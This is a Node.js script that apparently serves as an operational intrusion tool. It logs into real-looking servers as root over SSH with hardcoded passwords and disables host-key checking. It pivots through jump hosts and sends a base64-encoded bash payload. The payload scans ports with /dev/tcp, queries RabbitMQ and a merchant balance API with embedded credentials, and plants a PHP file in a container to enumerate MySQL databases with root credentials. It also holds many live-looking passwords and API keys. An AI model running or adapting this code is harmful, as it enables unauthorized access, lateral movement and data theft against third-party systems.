import { execSync } from 'node:child_process';

function run(cmd, timeout = 120000) {
  try {
    return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash' });
  } catch (e) {
    let s = 'ERR';
    if (e.status != null) s += ' rc=' + e.status;
    if (e.stdout) s += ' OUT:' + String(e.stdout).slice(-4000);
    if (e.stderr) s += ' ERR:' + String(e.stderr).slice(-2000);
    return s;
  }
}
const L = [];
const out = (...a) => { const s = a.join(' '); L.push(s); console.log(s); };
function sec(t, cmd, timeout) { out('===== ' + t); out(run(cmd, timeout)); }

const PW_STATIC = 'Sdfh32kje?h6rip%oisawfdsvrf32rf222sdvsvrdvmdvlksvASNvj;s';
const PW_ADMIN = 'y$13$MEhUtw.W3H4Q3lH.C0rRIeCAEtrFfRzxOY.VMQ';

// ---- script to run as root on 46.101.15.209 ----
const REMOTE = `
set +e
echo "==UID $(id -u) $(hostname) $(date -u +%FT%TZ)"
ip -4 addr 2>/dev/null | grep 'inet '
echo "==DOCKER"; docker ps --format '{{.Names}}|{{.Image}}|{{.Status}}' 2>&1 | head -10
probe(){ h=$1; p=$2; timeout 4 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "OPEN $h:$p" || echo "CLOSED $h:$p"; }
echo "==PORTS"
for hp in 185.177.92.60:22 185.177.92.60:80 185.177.92.60:3306 185.177.92.60:5672 185.177.92.60:15672 185.177.92.60:8091 185.177.95.199:22 185.177.95.199:80 185.177.95.199:443 185.177.95.199:3306 185.177.95.199:5672 185.177.95.199:15672 185.177.95.199:8091; do
  h=\${hp%:*}; p=\${hp#*:}; probe "$h" "$p"
done
echo "==RABBIT"
for h in 185.177.92.60 185.177.95.199; do
  echo "-- $h overview"
  curl -s -m 8 -u rabbitDogHot:rabbitDogHot_99_11 "http://$h:15672/api/overview" -w "\\nOV_CODE %{http_code} OV_SIZE %{size_download}\\n" | head -c 700; echo
  echo "-- $h queues"
  curl -s -m 8 -u rabbitDogHot:rabbitDogHot_99_11 "http://$h:15672/api/queues" -o /tmp/q_$h -w "Q_CODE %{http_code} Q_SIZE %{size_download}\\n"
  head -c 700 /tmp/q_$h 2>/dev/null; echo
done
echo "==ENGINEHTTP"
for h in 185.177.92.60 185.177.95.199; do
  echo "-- $h /"
  curl -s -m 8 -o /tmp/root_$h -w "ROOT %{http_code} %{size_download}\\n" "http://$h/"; head -c 200 /tmp/root_$h 2>/dev/null; echo
  echo "-- $h balance shop5"
  curl -s -m 10 -X POST --data 'api_key=EvqvzH-d9x6Dej0gGAyB3XZoMP8FTffi&shop_id=5' "http://$h/api-v1/balance" -w "\\nBAL %{http_code} %{size_download}\\n" | head -c 500; echo
done
echo "==MYSQL"
cat > /tmp/zzm.php <<'PHPEOF'
<?php
function t($h,$u,$p){
 echo "==MYSQL $h user=$u\\n";
 $m=@new mysqli($h,$u,$p,'',3306);
 if($m->connect_errno){ echo "ERR {$m->connect_errno} {$m->connect_error}\\n"; return; }
 echo "OK\\n";
 $r=$m->query("SHOW DATABASES");
 if($r){ while($x=$r->fetch_row()) echo "DB {$x[0]}\\n"; } else echo "QERR {$m->error}\\n";
 $m->close();
}
t("185.177.92.60","merch","merch_PASSWORD_2021");
t("185.177.95.199","root","ApI_Strong_paSSword_2021D");
?>
PHPEOF
docker cp /tmp/zzm.php php:/tmp/zzm.php 2>&1 | head -2
docker exec php php /tmp/zzm.php 2>&1 | head -c 4000
echo "==MYSQL host php direct"
command -v mysql || echo no_mysql
echo "==DONE209"
`;

const B64 = Buffer.from(REMOTE, 'utf8').toString('base64');

function sshcmd(user, host, pw, inner) {
  return "sshpass -p '" + pw + "' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 -o NumberOfPasswordPrompts=1 -o PreferredAuthentications=password,keyboard-interactive -o PubkeyAuthentication=no " + user + "@" + host + " '" + inner + "' 2>&1";
}
const remotecmd = "echo " + B64 + " | base64 -d > /tmp/zz27536.sh; bash /tmp/zz27536.sh";

out('==EGRESS ' + run("echo -n ipify=; curl -s -m 10 https://api.ipify.org; echo"));
sec('TOOLS', "for t in sshpass ssh nc curl base64; do printf '%s=%s ' \"$t\" \"$(command -v $t || echo none)\"; done; echo");
sec('INSTALL', "if ! command -v sshpass >/dev/null; then sudo apt-get update -qq >/dev/null 2>&1; sudo DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sshpass >/dev/null 2>&1; fi; command -v sshpass || echo NO_SSHPASS", 180000);

sec('SSH direct .209', sshcmd('root', '46.101.15.209', PW_ADMIN, remotecmd), 240000);
sec('SSH via .43->.209', sshcmd('root', '143.198.151.43', PW_STATIC, sshcmd('root', '46.101.15.209', PW_ADMIN, remotecmd)), 300000);
sec('SSH via .191->.209', sshcmd('root', '159.65.61.191', PW_STATIC, sshcmd('root', '46.101.15.209', PW_ADMIN, remotecmd)), 300000);

console.log('ZZOUT_END');
